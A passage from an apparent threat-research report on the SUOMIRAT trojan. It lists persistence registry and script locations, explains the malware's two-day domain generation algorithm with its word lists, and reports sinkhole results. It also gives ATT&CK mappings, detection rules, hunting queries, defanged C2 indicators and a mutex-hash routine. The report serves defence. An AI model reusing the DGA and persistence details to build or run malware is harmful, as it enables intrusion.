`%APPDATA%\Microsoft\AddIns` | | Group Policy script registration configuration | `HKLM\Software\Microsoft\Windows\CurrentVersion\Group Policy\Scripts\Startup`  
`HKLM\Software\Microsoft\Windows\CurrentVersion\Group Policy\Scripts\Shutdown`  
`HKLM\Software\Microsoft\Windows\CurrentVersion\Group Policy\Scripts\Logon`  
`HKLM\Software\Microsoft\Windows\CurrentVersion\Group Policy\State\Machine\Scripts\Startup`  
`HKCU\Software\Microsoft\Windows\CurrentVersion\Group Policy\Scripts\Logon` | | Group Policy script files | `%WINDIR%\System32\GroupPolicy\Machine\Scripts\scripts.ini`  
`%WINDIR%\System32\GroupPolicy\User\Scripts\scripts.ini` | | Terminal Server startup | `HKLM\Software\Microsoft\Windows NT\CurrentVersion\Terminal Server\Install\Software\Microsoft\Windows\CurrentVersion\Run` | | Domain/network script directories | `%LOGONSERVER%\NETLOGON`  
`\\%USERDNSDOMAIN%\NETLOGON`  
`\\%USERDNSDOMAIN%\SYSVOL\%USERDNSDOMAIN%\scripts` |

SUOMIRAT also includes a fallback persistence method using the `ThemeCache` registry value under `HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run`.

### DGA / Telemetry

SUOMIRAT implements a deterministic domain generation algorithm (DGA) embedded in the backdoor to identify its C2 infrastructure at runtime. During initialization, the implant calls the Win32 API `GetSystemTimePreciseAsFileTime` to retrieve the current UTC date and time, then divides the result by `0x2A300` (172,800 seconds = two days) to derive a time-window index. The malware then generates two domains per window across three consecutive windows (`previous`, `current`, `next`), providing six candidate C2 servers that the malware can use for a given day.

![DGA algorithm inside SUOMIRAT](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/f47fbece85c920a5.png)

Below is an example of the DGA domains used for November 30, 2026:

| Window | UTC period | Bucket | Domains | |:---- |:---- |:---- |:---- | | Previous | Nov 27–29 | 10392 | `cdnhash8202[.]com`,  
`globalupdate7834[.]net` | | Current | Nov 29–Dec 1 | 10393 | `syncjob4080[.]com`,  
`microrun2689[.]net` | | Next | Dec 1–3 | 10394 | `cdnbox7258[.]com`,  
`webupdate6281[.]net` |

Each domain is built from two embedded word lists containing 25 values, paired with a four-digit number and two TLD options (`syncjob4080[.]com`, `linkbyte9229[.]net`). The words all match similar themes around cloud/infrastructure/SaaS terminology.

Below are the word lists:

-   **Prefix words** - `azure`, `cloud`, `sync`, `win`, `micro`, `sys`, `tele`, `host`, `cdn`, `api`, `edge`, `core`, `net`, `web`, `app`, `data`, `link`, `node`, `base`, `stat`, `ops`, `global`, `auth`, `login`, `portal`
-   **Suffix list -** `update`, `service`, `metrics`, `drive`, `store`, `mail`, `box`, `run`, `task`, `job`, `guard`, `cast`, `stream`, `flow`, `byte`, `bit`, `hex`, `hash`, `crypt`, `key`, `pass`, `token`, `cert`, `sign`, `trust`

Our team registered the following three sinkhole domains in their active window during this investigation beginning on December 1:

-   `stattoken7426[.]com`
-   `corecrypt2705[.]net`
-   `basebyte4241[.]com`

Over the next two weeks, we observed beacon traffic from 170 unique IP addresses across 10 countries (Canada, China, Colombia, France, Germany, Indonesia, Sweden, Switzerland, the United Kingdom, and the United States). The United States and Canada accounted for the majority of observed victims at 79% and 14%, respectively. While identified verticals include education, government, residential broadband, telecommunications, and cloud services, the spread across consumer ISPs and unrelated sectors suggests opportunistic delivery via KongTuke rather than deliberate vertical targeting.

During the active windows when tracking our sinkholed domains, we observed the ClickFix prompts disappeared from the monitored compromised websites. During those same periods, the KongTuke controller endpoint also stopped returning the expected JavaScript loader URL. Since the delivery chain and SUOMIRAT’s C2 discovery use overlapping DGA-generated domains, these registrations may have affected new payload delivery while also providing visibility into existing infections. A full list of predicted DGA candidate domains for the next 365 days, including their generation windows and candidate ordering, is available [here](https://github.com/elastic/labs-releases/blob/main/indicators/suomirat/dga_domains.csv).

## REF1732 and MITRE ATT\\&CK

Elastic uses the [MITRE ATT\\&CK](https://attack.mitre.org/) (v20) framework to document common tactics, techniques, and procedures that threats use against enterprise networks.

### Tactics

Tactics represent the *why* of a technique or sub-technique; they’re the adversary's tactical goal, the reason for performing an action:

-   [Collection](https://attack.mitre.org/tactics/TA0009/)
-   [Command and Control](https://attack.mitre.org/tactics/TA0011/)
-   [Defense Impairment](https://attack.mitre.org/tactics/TA0112/)
-   [Discovery](https://attack.mitre.org/tactics/TA0007/)
-   [Execution](https://attack.mitre.org/tactics/TA0002/)
-   [Exfiltration](https://attack.mitre.org/tactics/TA0010/)
-   [Lateral Movement](https://attack.mitre.org/tactics/TA0008/)
-   [Persistence](https://attack.mitre.org/tactics/TA0003/)
-   [Resource Development](https://attack.mitre.org/tactics/TA0042/)
-   [Stealth](https://attack.mitre.org/tactics/TA0005/)

### Techniques

Techniques represent how an adversary achieves a tactical goal by performing an action:

-   [Application Layer Protocol: Web Protocols](https://attack.mitre.org/techniques/T1071/001/)
-   [Automated Collection](https://attack.mitre.org/techniques/T1119/)
-   [BITS Jobs](https://attack.mitre.org/techniques/T1197/)
-   [Command and Scripting Interpreter](https://attack.mitre.org/techniques/T1059/)
-   [Compromise Infrastructure: Server](https://attack.mitre.org/techniques/T1584/004/)
-   [Data from Local System](https://attack.mitre.org/techniques/T1005/)
-   [Data Staged: Local Data Staging](https://attack.mitre.org/techniques/T1074/001/)
-   [Deobfuscate/Decode Files or Information](https://attack.mitre.org/techniques/T1140/)
-   [Domain Trust Discovery](https://attack.mitre.org/techniques/T1482/)
-   [Dynamic Resolution: Domain Generation Algorithms](https://attack.mitre.org/techniques/T1568/002/)
-   [Encrypted Channel: Symmetric Cryptography](https://attack.mitre.org/techniques/T1573/001/)
-   [Exfiltration Over C2 Channel](https://attack.mitre.org/techniques/T1041/)
-   [Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/)
-   [Lateral Tool Transfer](https://attack.mitre.org/techniques/T1570/)
-   [Network Service Discovery](https://attack.mitre.org/techniques/T1046/)
-   [Network Share Discovery](https://attack.mitre.org/techniques/T1135/)
-   [Obfuscated Files or Information: Software Packing](https://attack.mitre.org/techniques/T1027/002/)
-   [Process Discovery](https://attack.mitre.org/techniques/T1057/)
-   [Process Injection](https://attack.mitre.org/techniques/T1055/)
-   [Reflective Code Loading](https://attack.mitre.org/techniques/T1620/)
-   [Remote Services: SMB/Windows Admin Shares](https://attack.mitre.org/techniques/T1021/002/)
-   [Screen Capture](https://attack.mitre.org/techniques/T1113/)
-   [Subvert Trust Controls: Mark-of-the-Web Bypass](https://attack.mitre.org/techniques/T1553/005/)
-   [System Binary Proxy Execution](https://attack.mitre.org/techniques/T1218/)
-   [System Information Discovery](https://attack.mitre.org/techniques/T1082/)
-   [System Network Configuration Discovery](https://attack.mitre.org/techniques/T1016/)
-   [User Execution: Malicious Copy and Paste](https://attack.mitre.org/techniques/T1204/004/)

## Detecting and preventing REF1732

### Detection and prevention rules

The following endpoint prevention and detection rules address behaviors associated with REF1732:

-   [Suspicious Command Execution via Windows Run](http://github.com/elastic/protections-artifacts/blob/main/behavior/rules/windows/execution_suspicious_command_execution_via_windows_run.toml)
-   [Potential ClickFix Command via Windows Run Dialog](https://github.com/elastic/detection-rules/blob/main/rules/windows/execution_windows_clickfix_runmru.toml)
-   [Potential HawkEyes Stealer Infection](https://github.com/elastic/protections-artifacts/blob/main/behavior/rules/windows/discovery_potential_hawkeyes_stealer_infection.toml)
-   [Download Activity via a Headless Browser](https://github.com/elastic/protections-artifacts/blob/main/behavior/rules/windows/command_and_control_download_activity_via_a_headless_browser.toml)
-   [Suspicious Descendant Process Execution via Windows Run](https://github.com/elastic/protections-artifacts/blob/main/behavior/rules/windows/execution_suspicious_descendant_process_execution_via_windows_run.toml)
-   [Native API Call from Unsigned Module](https://github.com/elastic/protections-artifacts/blob/main/behavior/rules/windows/defense_evasion_native_api_call_from_unsigned_module.toml)
-   [Suspicious Memory Protection Change via VirtualProtect](https://github.com/elastic/protections-artifacts/blob/main/behavior/rules/windows/defense_evasion_suspicious_memory_protection_change_via_virtualprotect.toml)
-   [Unbacked Shellcode from Unsigned Module](https://github.com/elastic/protections-artifacts/blob/main/behavior/rules/windows/defense_evasion_unbacked_shellcode_from_unsigned_module.toml)
-   [Potential File Download via a Headless Browser](https://github.com/elastic/detection-rules/blob/main/rules/windows/command_and_control_headless_browser.toml)
-   [Windows.Trojan.SuomiRAT](https://github.com/elastic/protections-artifacts/blob/main/yara/rules/Windows_Trojan_SuomiRAT.yar)

### Hunting queries

File creation in user theme’s folder

```python
FROM logs-endpoint.events.file-*
| WHERE event.category == "file" AND event.action == "creation" AND TO_LOWER(file.path) LIKE """c:\\users\\*\\appdata\\roaming\\microsoft\\windows\\themes\\vclreg.exe"""
```

Network connections based on extensions in command line

```sql
FROM logs-endpoint.events.network-*| WHERE process.name == "vclreg.exe" AND (TO_LOWER(process.command_line) LIKE "*bpl*" OR TO_LOWER(process.command_line) LIKE "*dat*")
```

File modifications to debug file

```
FROM logs-endpoint.events.file-*
| WHERE event.category == "file" AND event.action == "modification" AND file.name: "v.txt"
```

## Observables and indicators of compromise

This research discusses the following observables:

| Observable | Type | Name | Reference | |:---- |:---- |:---- |:---- | | `2e6d1fbb7b63f4f284931d61a4fe8d7ca796812d14350289e5cab82e9862b48f` | SHA-256 | `vclimg370.bpl` | SUOMIRAT | | `8232e7c54717dd64532a0942a2e16d59c9713ba73ad4028922b039527515d0b1` | SHA-256 | `vclimg370.bpl` | SUOMIRAT | | `182464195b349309998c3eb07ae16e5fcaa12867f16089c6d946880c9a3ea87c` | SHA-256 | `vclimg370.bpl` | SUOMIRAT | | `ed3c5de5a9a9a3082b3e66d3138e866d26435b3a9eb518ebc05d4242ea77cfa0` | SHA-256 | `vclimg370.bpl` | SUOMIRAT | | `cc35a8c69dec2140c8df50c95ba3b0faa2b83e794846c067265f619966086372` | SHA-256 | | Batch file | | `84b732858159de26ba44b079870cdea0e90583c0165e85a840108ec8039ed775` | SHA-256 | | Batch file | | `101415ccdb892b1d2b567fc719afc063f7844ca517a919a2452989b74f138b1e` | SHA-256 | | Batch file | | `0a24f3799389010ffe3dccbca13fa9d4a91c429d1e7db5f25a9293263d546dc5` | SHA-256 | | Batch file | | `aa0507d4629f1d74a13bc9b78d486322b9ede87c48d925bff6c4044589e8d43a` | SHA-256 | | Batch file | | `0fa6f0913269fa1390ec1ee288d023b336c2d87ba0b1c06cc5806ae39931ed81` | SHA-256 | | Batch file | | `8b2658a47e119be434d91ef43784de82426265541f871adf2d28f03a1f3418ce` | SHA-256 | | KongTuke JavaScript loader | | `cdnbox7258[.]com` | domain-name | | SUOMIRAT C2 | | `syncjob4080[.]com` | domain-name | | SUOMIRAT C2 | | `webupdate6281[.]net` | domain-name | | SUOMIRAT C2 | | `authmail8781[.]net` | domain-name | | SUOMIRAT C2 |

## References

-   [https\\://github.com/PaloAltoNetworks/Unit42-timely-threat-intel/blob/main/2026-08-12-ClickFix-Campaign-Abuses-Mozilla-Firefox-Binary.txt](https://github.com/PaloAltoNetworks/Unit42-timely-threat-intel/blob/main/2026-08-12-ClickFix-Campaign-Abuses-Mozilla-Firefox-Binary.txt)
-   [https\\://ohey.ca/research/kongtuke-canada-dry-clickfix/](https://ohey.ca/research/kongtuke-canada-dry-clickfix/)
-   [https\\://kbourdakos.gr/articles/supply-chain-clickfix-rotating-c2-wordpress-backdoor.html](https://kbourdakos.gr/articles/supply-chain-clickfix-rotating-c2-wordpress-backdoor.html)
-   [https\\://www.ibm.com/think/x-force/interlock-and-rhysida-within-the-ransonware-ecosystem](https://www.ibm.com/think/x-force/interlock-and-rhysida-within-the-ransonware-ecosystem)

## Appendix

Mutex algorithm

```powershell
def modified_fnv1a_64(data: bytes) -> int:
    h = 0xCBF29CE484222325
    prime = 0x100000001B3
    for b in data:
        h = b ^ ((prime * h) & 0xFFFFFFFFFFFFFFFF)
    return h

data = b"suomi_com_guard_" + "DESKTOP-QV4TDIE".encode('utf-16-le')
print(f"{modified_fnv1a_64(data):016x}")

eca492c96f13c401
```
